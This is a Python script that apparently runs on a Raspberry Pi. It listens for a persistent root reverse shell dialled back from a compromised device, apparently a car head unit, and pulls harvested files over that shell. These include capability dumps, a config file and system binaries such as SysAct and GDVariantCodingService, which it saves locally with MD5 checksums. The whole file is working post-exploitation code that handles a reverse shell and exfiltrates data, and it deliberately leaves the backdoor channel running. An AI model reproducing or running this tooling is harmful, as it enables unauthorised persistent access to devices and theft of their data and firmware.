import socket, time, base64, os, hashlib, re
# channel-catch.py — Pi side of the root-channel uptime channel. Listens :4004, catches the full-caps
# reverse shell root-channel dials back, and pulls the fc harvest from /var/opt/swmp/mbtk/fc (persistent,
# survives reboot) via raw cat over the channel (reliable for the ~10MB binaries the one-shot
# base64 pull couldn't move). Leaves root-channel running (it's the uptime channel); only closes our socket.
PORT=4004
OUT=os.environ.get("FC_OUT",os.path.expanduser("~/mbtk_artifacts/fc"))
SRC=os.environ.get("FC_SRC","/var/opt/swmp/mbtk/fc")
FILES=[  # (hu_filename, is_base64, out_name)
 ("fc_caps.txt",False,"fc_caps.txt"),
 ("fc_harvest.txt",False,"fc_harvest.txt"),
 ("premise.txt",False,"premise.txt"),
 ("_var_opt_swmp_pss_config.cfg.b64",True,"pss_config.cfg"),
 ("_opt_sys_bin_SysAct.b64",True,"SysAct"),
 ("_opt_sys_bin_GDVariantCodingService.b64",True,"GDVariantCodingService"),
]
def recvb(conn,end,dl=600):
    conn.settimeout(5); buf=b""; em=end.encode(); t=time.time()+dl
    while time.time()<t:
        try:
            c=conn.recv(262144)
            if c:
                buf+=c
                if em in buf: break
            else: time.sleep(0.2)
        except socket.timeout: continue
        except: time.sleep(0.2)
    return buf
def sh(conn,cmd,wait=2,cap=1_000_000):
    conn.sendall((cmd+"\n").encode()); time.sleep(wait); out=b""; conn.settimeout(4)
    try:
        while True:
            c=conn.recv(65536)
            if not c: break
            out+=c
            if len(out)>cap: break
    except: pass
    return out.decode("utf-8","replace")
def pull(conn,hu,is_b64,out):
    src=f"{SRC}/{hu}"; tag=re.sub(r'\W','_',out); Sl="@@S_"+tag+"@@"; El="@@E_"+tag+"@@"
    # markers from shell vars -> the literal sentinel appears ONLY in real output, never in the echoed command line.
    # (raw cat, not base64, is deliberate here: these are the ~10MB harvest files the one-shot base64 pull couldn't move.)
    conn.sendall((f"A=@@; B=@@; echo ${{A}}S_{tag}${{B}}; cat {src} 2>/dev/null; echo ${{A}}E_{tag}${{B}}\n").encode())
    blob=recvb(conn,El).decode("utf-8","replace")
    i=blob.rfind(Sl); j=blob.find(El,i+len(Sl)) if i>=0 else -1
    if i<0 or j<0: print(f"[ctl] {out}: markers missing ({len(blob)}c)",flush=True); return False
    body=blob[i+len(Sl):j]
    if is_b64:
        try: raw=base64.b64decode("".join(body.split()))
        except Exception as e: print(f"[ctl] {out}: decode fail {e}",flush=True); return False
    else:
        raw=body.strip("\r\n").encode()
    os.makedirs(OUT,exist_ok=True); open(os.path.join(OUT,out),"wb").write(raw)
    print(f"[ctl] {out}: {len(raw)}B md5={hashlib.md5(raw).hexdigest()}",flush=True); return True
def main():
    os.makedirs(OUT,exist_ok=True)
    s=socket.socket(socket.AF_INET,socket.SOCK_STREAM); s.setsockopt(socket.SOL_SOCKET,socket.SO_REUSEADDR,1)
    s.bind(("0.0.0.0",PORT)); s.listen(1); s.settimeout(int(os.environ.get("FC_WAIT","300")))
    print(f"[ctl] listening :{PORT} for root-channel full-caps shell...",flush=True)
    try: conn,a=s.accept()
    except socket.timeout: print("[ctl] no root-channel connect in time",flush=True); return
    print("[ctl] root-channel shell from",a,flush=True); conn.settimeout(5); time.sleep(1)
    print("[ctl] id:",sh(conn,"id").strip()[-50:],flush=True)
    ok=0
    for hu,isb,out in FILES:
        if pull(conn,hu,isb,out): ok+=1
    print(f"[ctl] DONE {ok}/{len(FILES)} -> {OUT} (root-channel left running)",flush=True)
    conn.close(); s.close()
main()
